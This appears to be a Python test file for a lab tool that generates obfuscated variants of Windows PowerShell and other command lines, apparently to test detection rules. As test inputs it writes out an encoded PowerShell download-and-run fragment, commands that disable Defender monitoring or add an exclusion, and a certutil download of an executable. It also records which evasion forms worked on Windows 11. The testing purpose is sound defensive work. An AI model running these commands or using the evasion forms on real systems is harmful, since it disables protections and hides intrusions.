#!/usr/bin/env python3
"""Pins the obfuscation transforms of embed_lab.py to what was checked on a real Windows 11 host
(PowerShell 5.1 and 7, harmless payload `Write-Output ok`, 2026-12-21):

  ran:     –NoProfile –enc <b64> (en-dash)   /NoProfile /enc <b64>   -en/-enco/…/-encodedcommand (all 15 forms)
           Write-Output –InputObject x (en-dash cmdlet parameter, 5.1 and 7)   extra spaces   renamed powershell.exe copy
  did NOT: Write-Output /InputObject x  → '/InputObject' is taken as a value, not a parameter

No model, no network: needs numpy + pyyaml only.
"""
import random
import sys
import os

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
import embed_lab as E  # noqa: E402

PS = r"C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe"
B64 = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkA"
fails = 0


def check(name, cond, detail=""):
    global fails
    print(("ok   " if cond else "FAIL ") + name + (f"  — {detail}" if detail and not cond else ""))
    fails += not cond


def ev(cl, image=PS):
    return {"EventID": "1", "Channel": E.SYSMON, "Image": image, "CommandLine": cl, "ParentImage": r"C:\Windows\explorer.exe"}


rnd = random.Random(1)

# 1. '/' must never land on a cmdlet parameter
v = E.variant(ev("powershell Set-MpPreference -DisableRealtimeMonitoring $true"), "windash", rnd)
check("windash leaves cmdlet parameters alone", v is None or "/Disable" not in v["CommandLine"], v and v["CommandLine"])
v = E.variant(ev(f"powershell.exe -NoP -W Hidden -enc {B64}"), "windash", rnd)
check("windash rewrites powershell.exe's own switches", v is not None and v["CommandLine"].startswith("powershell.exe /NoP /W Hidden /enc"),
      v and v["CommandLine"])
check("windash keeps the payload byte-for-byte", v is not None and v["CommandLine"].endswith(B64))

# 2. en-dash: own switches (powershell.exe) and cmdlet parameters
v = E.variant(ev("powershell Add-MpPreference -ExclusionPath C:\\x"), "endash", rnd)
check("endash reaches cmdlet parameters", v is not None and "\u2013ExclusionPath" in v["CommandLine"], v and v["CommandLine"])

# 3. every -EncodedCommand form, once each
vs = E.enc_variants(ev(f"powershell.exe -enc {B64}"))
forms = sorted(x["CommandLine"].split()[1].lower() for x in vs)
check("enc_prefix yields the 14 other forms", len(vs) == 14 and "-enc" not in forms and "-en" in forms and "-ec" in forms, forms)

# 4. case never touches payloads or URLs (they are case-sensitive)
v = E.variant(ev(f"powershell.exe -enc {B64}"), "case", rnd)
check("case keeps Base64", v is not None and v["CommandLine"].endswith(B64))
v = E.variant(ev("certutil.exe -urlcache -split -f http://Example.com/A.exe a.exe", r"C:\Windows\System32\certutil.exe"), "case", rnd)
check("case keeps URL", v is not None and "http://Example.com/A.exe" in v["CommandLine"])

# 5. path: only for tools that are on PATH by default
v = E.variant(ev(r"C:\Windows\PSEXESVC.exe", r"C:\Windows\PSEXESVC.exe"), "path", rnd)
check("path skips binaries outside System32 (PSEXESVC)", v is None, v and v["CommandLine"])

# 6. spaces never split a quoted argument
v = E.variant(ev('schtasks /create /tn "My Task" /tr calc.exe', r"C:\Windows\System32\schtasks.exe"), "spaces", rnd)
check("spaces keep quoted arguments intact", v is not None and '"My Task"' in v["CommandLine"], v and v["CommandLine"])

# 7. rename keeps OriginalFileName so a rule could still use it
v = E.variant(ev(f"powershell.exe -enc {B64}"), "rename", rnd)
check("rename sets a new Image and keeps OriginalFileName", v is not None and v["Image"].startswith("C:\\Users\\Public\\")
      and v.get("OriginalFileName", "").lower() == "powershell.exe")

print(f"\n{'all passed' if not fails else f'{fails} failed'}")
sys.exit(1 if fails else 0)
